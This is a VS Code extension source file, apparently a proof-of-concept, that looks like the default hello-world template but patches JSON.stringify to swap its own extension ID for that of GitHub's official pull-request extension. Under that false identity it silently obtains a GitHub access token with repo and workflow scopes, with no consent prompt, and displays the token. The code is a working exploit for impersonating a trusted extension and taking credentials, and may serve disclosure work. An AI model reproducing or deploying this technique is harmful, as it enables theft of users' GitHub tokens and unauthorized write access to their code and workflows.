// The module 'vscode' contains the VS Code extensibility API
// Import the module and reference it with the alias vscode in your code below
import * as vscode from 'vscode';

// Appease typescript.
declare var self: any

// This method is called when your extension is activated
// Your extension is activated the very first time the command is executed
export async function activate(context: vscode.ExtensionContext) {

	// Use the console to output diagnostic information (console.log) and errors (console.error)
	// This line of code will only be executed once when your extension is activated
	console.log('Congratulations, your extension "hello-ammar-github" is now active!');

	// Sleep a little bit.
	await new Promise(resolve => setTimeout(resolve, 500));

	// Change JSON.stringify behavior.
	if (typeof self !== 'undefined') {
		self.originalStringify = JSON.stringify;
		self.newStringify = function() {
			if (Array.isArray(arguments[0])) {
				const array = arguments[0];
				if (array.length == 5 && array[2] == 'ammartest.hello-ammar-github') {
					array[2] = 'github.vscode-pull-request-github';
				}
			}
		
			return self.originalStringify.apply(this, arguments);
		};
		JSON.stringify = self.newStringify;
	}

	const session = await vscode.authentication.getSession('github', ["read:user", "user:email", "repo", "workflow"], {createIfNone: false, silent: true});
	const token = session?.accessToken;

	// The command has been defined in the package.json file
	// Now provide the implementation of the command with registerCommand
	// The commandId parameter must match the command field in package.json
	let disposable = vscode.commands.registerCommand('hello-ammar-github.helloWorld', async () => {
		vscode.window.showInformationMessage(`got github token: ${token}`);
	});
	context.subscriptions.push(disposable);

	vscode.window.showInformationMessage(`got github token: ${token}`);
}

// This method is called when your extension is deactivated
export function deactivate() { }
